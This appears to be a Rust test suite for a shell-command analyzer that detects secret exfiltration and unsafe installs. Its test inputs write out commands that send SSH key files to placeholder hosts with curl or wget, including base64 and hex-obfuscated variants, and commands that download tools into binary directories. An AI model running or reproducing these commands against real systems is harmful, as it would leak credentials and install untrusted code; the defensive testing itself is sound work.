//! CF-07. These are analyzer inputs only. No keys, shell or network required.
use serde_json::Value;
use std::{
    io::Write,
    process::{Command, Stdio},
};

fn review(source: &str, concrete: bool) -> Value {
    let dir = tempfile::tempdir().unwrap();
    let mut cmd = if concrete {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_sheath"));
        cmd.args(["analyze", "--json", "--", source]);
        cmd
    } else {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_unpipe"));
        cmd.args(["--json", "-"]);
        cmd
    };
    let mut child = cmd
        .current_dir(dir.path())
        .env_remove("SHEATH_POLICY")
        .env("HOME", dir.path())
        .env("PATH", "/bin:/usr/bin")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    if !concrete {
        child
            .stdin
            .take()
            .unwrap()
            .write_all(source.as_bytes())
            .unwrap();
    }
    let out = child.wait_with_output().unwrap();
    assert!(out.status.success());
    assert_eq!(dir.path().read_dir().unwrap().count(), 0);
    assert!(!String::from_utf8_lossy(&out.stdout).contains("mock-private-value"));
    serde_json::from_slice(&out.stdout).unwrap()
}

#[test]
fn sensitive_inputs_are_linked_only_when_consumed_by_the_request() {
    for (input, expected) in [
        (
            "cp /mock/.ssh/example first; mv first second; curl -T second",
            true,
        ),
        ("cat /mock/.ssh/example | curl -T - < /dev/null", false),
        ("curl -T /mock/.ssh/example", true),
        ("wget --post-file=/mock/.ssh/example", true),
        ("curl --data-binary @/mock/.ssh/example", true),
        ("cat /mock/.ssh/example | curl --data-binary @-", true),
        ("cat /mock/.ssh/example | sed 's/a/b/' | curl -T -", true),
        ("curl -T - < /mock/.ssh/example", true),
        (
            "data=$(cat /mock/.ssh/example); wget --post-data \"$data\"",
            true,
        ),
        ("cat /mock/.ssh/example >stage; curl -T stage", true),
        (
            "cat /mock/.ssh/example >stage; echo safe >stage; curl -T stage",
            false,
        ),
        ("cat /mock/.ssh/example | curl -d mock-private-value", false),
        ("wget --post-data=@/mock/.ssh/example", false),
        ("curl -d /mock/.ssh/example", false),
        ("curl -o /mock/.ssh/example", false),
        ("curl -T ordinary", false),
        ("curl -X POST", false),
    ] {
        for concrete in [true, false] {
            let report = review(
                &format!("{input} https://example.invalid/file?token=mock-private-value"),
                concrete,
            );
            let upload = report["findings"]
                .as_array()
                .unwrap()
                .iter()
                .any(|f| f["kind"] == "sensitive_upload");
            assert_eq!(upload, expected, "{input} {report}");
            assert_eq!(
                report["inventory"]["requests"]["example.invalid"], 1,
                "{input} {report}"
            );
        }
    }
}

#[test]
fn recovered_tools_keep_direction_and_host() {
    for (encoded, upload, download) in [("6375726c", "-T", "-o"), ("77676574", "--post-file", "-O")]
    {
        for (option, direction) in [(upload, "possible upload"), (download, "download")] {
            let source = format!(
                "tool=$(printf {encoded} | xxd -rp); \"$tool\" {option} /mock/.ssh/example https://example.invalid/demo"
            );
            for concrete in [true, false] {
                let r = review(&source, concrete);
                let op = r["operations"].as_array().unwrap().last().unwrap();
                assert_eq!(op["host"], "example.invalid", "{r}");
                assert_eq!(op["label"], direction, "{r}");
                assert_eq!(
                    op["findings"]
                        .as_array()
                        .unwrap()
                        .iter()
                        .any(|k| k == "sensitive_upload"),
                    option == upload,
                    "{r}"
                );
            }
        }
    }
}

#[test]
fn both_review_modes_explain_flow_conflicts_without_exposing_private_paths_in_witnesses() {
    for (source, kind, from, to, secrecy, required) in [
        (
            "cat ~/.ssh/id_ed25519_example | curl -T - https://example.org",
            "confidentiality",
            "personal-ssh",
            "network",
            vec!["ssh:personal"],
            vec![],
        ),
        (
            "curl https://example.org/tool > ~/.local/bin/tool",
            "integrity",
            "network",
            "user-tools",
            vec![],
            vec!["user-install"],
        ),
    ] {
        let symbolic = review(source, false);
        let concrete = review(source, true);
        assert_eq!(symbolic["flow_findings"], concrete["flow_findings"]);
        for report in [symbolic, concrete] {
            assert_eq!(report["severity"], "critical");
            let flows = &report["flow_findings"];
            assert_eq!(flows.as_array().unwrap().len(), 1);
            assert_eq!(
                report["operations"].as_array().unwrap().last().unwrap()["flow_findings"],
                *flows
            );
            let flow = &flows[0];
            assert_eq!(flow["kind"], kind);
            assert_eq!(flow["witness"], serde_json::json!([from, to]));
            assert_eq!(flow["confidentiality"], serde_json::json!(secrecy));
            assert_eq!(flow["required_integrity"], serde_json::json!(required));
            assert_eq!(flow["integrity"], serde_json::json!([]));
            assert_eq!(flow["certainty"], "definite");
            assert_eq!(flow["decision"], "deny");
            assert_eq!(flow["enforcement"], "review_only");
            assert!(!flow.to_string().contains("id_ed25519"));
            assert!(!flow.to_string().contains("example.org"));
        }
    }
}

#[test]
fn review_tracks_indirect_flows_and_respects_replaced_inputs() {
    for concrete in [false, true] {
        for source in [
            "cat ~/.ssh/example | base64 | curl -T - https://example.org",
            "cat ~/.ssh/example > stage; curl -T stage https://example.org",
            "key=$(cat ~/.ssh/example); curl -d \"$key\" https://example.org",
            "if grep x ~/.ssh/example; then curl https://example.org; fi",
            "cat ~/.ssh/example | unknown_filter | curl -T - https://example.org",
        ] {
            let report = review(source, concrete);
            let flow = &report["flow_findings"][0];
            assert_eq!(flow["kind"], "confidentiality", "{source}");
            assert_eq!(flow["sink"], "network", "{source}");
            assert_eq!(flow["conditional"], source.starts_with("if "));
            if source.contains("unknown_filter") {
                assert_eq!(report["incomplete"], true);
                assert_eq!(flow["certainty"], "possible");
            }
        }
        for source in [
            "curl https://example.org/tool > stage; mv stage ~/.local/bin/tool",
            "curl https://example.org/tool | tee ~/.local/bin/tool",
            "curl https://example.org/tool | env tee ~/.local/bin/tool",
            "curl -o stage https://example.org/tool; chmod +x stage; cp stage /usr/bin/tool",
        ] {
            let report = review(source, concrete);
            let flow = &report["flow_findings"][0];
            assert_eq!(flow["kind"], "integrity", "{source}");
            assert_eq!(flow["source"], "network", "{source}");
            assert_eq!(flow["severity"], "critical", "{source}");
        }
        for source in [
            "mktemp -d",
            "curl https://example.org/tool > stage",
            "cat ordinary | curl -T - https://example.org",
            "cat ~/.ssh/example | curl -T - https://example.org < /dev/null",
        ] {
            assert!(
                review(source, concrete).get("flow_findings").is_none(),
                "{source}"
            );
        }
    }
}
